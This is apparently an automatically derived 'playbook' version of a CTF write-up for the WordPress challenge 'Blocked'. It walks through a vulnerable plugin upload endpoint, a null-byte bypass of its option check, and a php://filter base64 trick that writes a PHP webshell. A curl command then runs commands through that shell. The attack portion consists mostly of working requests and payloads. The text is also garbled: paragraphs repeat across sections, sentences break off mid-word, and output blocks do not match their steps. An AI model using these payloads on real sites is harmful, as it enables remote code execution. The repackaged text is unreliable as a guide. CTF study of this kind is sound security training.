# Blocked

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F84ABAD9B2ED829C`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Blocked/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Blocked/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

7 solves / 919 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

7 solves / 919 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blocked and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Bypassing Validations
- Bypassing Validations (command 2)

## Tools

curl, strings, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called test-plugin. It also set the directory /var/www/html/wp-content/uploads/'s permission to writable and readable. After a quick look of the plugin's source code, we can see that it has registered a REST API route at path /test/upload/ with callback function upload_something

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.24|22:38:34(HKT)]
└> file attachment.zip
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.24|22:38:35(HKT)]
└> unzip attachment.zip
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh
  inflating: server-given/Makefile
  inflating: server-given/.DS_Store
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile
   creating: server-given/docker/wordpress/toolbox/plugins/
   creating: server-given/docker/wordpress/toolbox/plugins/test-plugin/
  inflating: server-given/docker/wordpress/toolbox/plugins/test-plugin/test-plugin.php
  inflating: server-given/docker/wordpress/toolbox/Dockerfile
 extracting: server-given/flag.txt
  inflating: server-given/Dockerfile
  inflating: server-given/.env
  inflating: server-given/docker-compose.yml
```

**Expected:** [...]
$(WP_CLI) plugin activate test-plugin
[...]
@chmod -R 755 /var/www/html/wp-content/uploads/
...
add_action("init", "set");
[...]
function set(){
    update_option("secretword_is_true", "anything");
}
...
function upload_something($request){
    $body = $request->get_json_params();
    $content = $body['content'];
    $name = $body['name'];
    [...]
    $write = <<<EOF
        <?php
            exit('ha?');
            // $content

    EOF;

    file_put_contents($name . '.php', $write);
    return rest_ensure_response( "success" );
}

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with a plugin called test-plugin. It also set the directory /var/www/html/wp-content/uploads/'s permission to writable and readable. After a quick look of the plugin's source code, we can see that it has registered a REST API route at path /test/upload/ with callback function upload_something

```php
function register_endpoints(){
    register_rest_route( 'test', '/upload/(?P\w+)', [
        'methods' => WP_Rest_Server::CREATABLE,
        'callback' => 'upload_something',
        'permission_callback' => 'check_request',
    ]);
}
```

**Expected:** [...]
$(WP_CLI) plugin activate test-plugin
[...]
@chmod -R 755 /var/www/html/wp-content/uploads/
...
add_action("init", "set");
[...]
function set(){
    update_option("secretword_is_true", "anything");
}
...
function upload_something($request){
    $body = $request->get_json_params();
    $content = $body['content'];
    $name = $body['name'];
    [...]
    $write = <<<EOF
        <?php
            exit('ha?');
            // $content

    EOF;

    file_put_contents($name . '.php', $write);
    return rest_ensure_response( "success" );
}

### exploitation: Bypassing Validations

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so

```php
function check_request( $request ) {
    $some_value = trim( strtolower( $request['somevalue'] ) );
    if( empty( $some_value ) ) {
       return false;
    }
 
    if( ! preg_match( '/^secretword_/i', $some_value) ) {
       return false;
    }
 
    if( $some_value == 'secretword_is_true' ) {
       return false;
    }
    
    return true;
}
```

**Expected:** function upload_something($request){
    $body = $request->get_json_params();
    [...]
    $name = $body['name'];
    $some_value = trim( strtolower( $request['somevalue'] ) );

    if(!get_option($some_value)){
        echo "blocked";
        exit(); 
    }

    if(strlen($name) > 105){
        echo "blocked.";
        exit();
    }
    [...]
}
...
HTTP/1.1 200 OK
[...]
Content-Length: 9
Content-Type: application/json; charset=UTF-8

"success"

### exploitation: Bypassing Validations (command 2)

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so

Documented artifact:
POST /?rest_route=/test/upload/anything HTTP/1.1
Host: {target_ip}:9199
Content-Length: 92
Content-Type: application/json;charset=UTF-8

{
    "name": "foo",
    "somevalue": "secretword_\u0000is_true",
    "content": "bar"
}

**Expected:** function upload_something($request){
    $body = $request->get_json_params();
    [...]
    $name = $body['name'];
    $some_value = trim( strtolower( $request['somevalue'] ) );

    if(!get_option($some_value)){
        echo "blocked";
        exit(); 
    }

    if(strlen($name) > 105){
        echo "blocked.";
        exit();
    }
    [...]
}
...
HTTP/1.1 200 OK
[...]
Content-Length: 9
Content-Type: application/json; charset=UTF-8

"success"

### exploitation: Bypassing Validations (command 3)

Now, before it invoke the callback function upload_something, it first checks the permission via function check_request: Which checks if the request parameter somevalue is starts with secretword_ and is not loosely equal to string secretword_is_true. If all the validations are passed (Return true), the callback function upload_something will be invoked. However, in this callback function, it also has some validations: As you can see, it'll first check if the option name (Our request parameter so

```bash
mysql> SELECT 'secretword_\0is_true';
+---------------------+
| secretword_         |
+---------------------+
| secretword_ is_true |
+---------------------+
mysql> SELECT * FROM wp_options WHERE option_name = 'secretword_\0is_true';
+-----------+--------------------+--------------+----------+
| option_id | option_name        | option_value | autoload |
+-----------+--------------------+--------------+----------+
|       188 | secretword_is_true | anything     | auto     |
+-----------+--------------------+--------------+----------+
```

**Expected:** function upload_something($request){
    $body = $request->get_json_params();
    [...]
    $name = $body['name'];
    $some_value = trim( strtolower( $request['somevalue'] ) );

    if(!get_option($some_value)){
        echo "blocked";
        exit(); 
    }

    if(strlen($name) > 105){
        echo "blocked.";
        exit();
    }
    [...]
}
...
HTTP/1.1 200 OK
[...]
Content-Length: 9
Content-Type: application/json; charset=UTF-8

"success"

### analysis: Arbitrary File Write

Now, the PHP script that we're writing is in the comment section. It also immediately call PHP function exit to stop its execution: Since we can control the start of the filename, we can leverage PHP filter chain to first remove the original PHP code by base64 decoding (convert.base64-decode). Then, we can inject our content into the PHP script, which is a base64 encoded payload. Since our content is base64 encoded, the filter chain will decode our payload, which will be a valid PHP syntax. Fina

Documented artifact:
php://filter/write=convert.base64-decode/resource=./shell

**Expected:** function upload_something($request){
    [...]
    $write = <<<EOF
        <?php
            exit('ha?');
            // $content

    EOF;

    file_put_contents($name . '.php', $write);
    [...]
}

### exploitation: Exploitation

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG>

Documented artifact:
POST /?rest_route=/test/upload/anything HTTP/1.1
Host: {target_ip}:9199
Content-Length: 215
Content-Type: application/json;charset=UTF-8

{
    "name": "php://filter/write=convert.base64-decode/resource=/var/www/html/wp-content/uploads/shell",
    "somevalue": "secretword_is_\u0000true",
    "content": "aPD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+"
}

### exploitation: Exploitation (command 2)

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 3)

Armed with above information, we can write our PHP webshell via the following POST request: Base64 decoded payload: Note: The a character in the beginning is for padding. Otherwise the base64 decode filter chain will combine the original code and decode the wrong payload. After that, we can use our PHP webshell to get the flag: Flag: <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Blocked)-[2025.02.26|17:46:49(HKT)]
└> curl --get http://{target_ip}:9199/wp-content/uploads/shell.php --data-urlencode 'cmd=cat /flag*.txt'
��^�+ak��<REDACTED_FLAG>
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Blocked/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Blocked/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
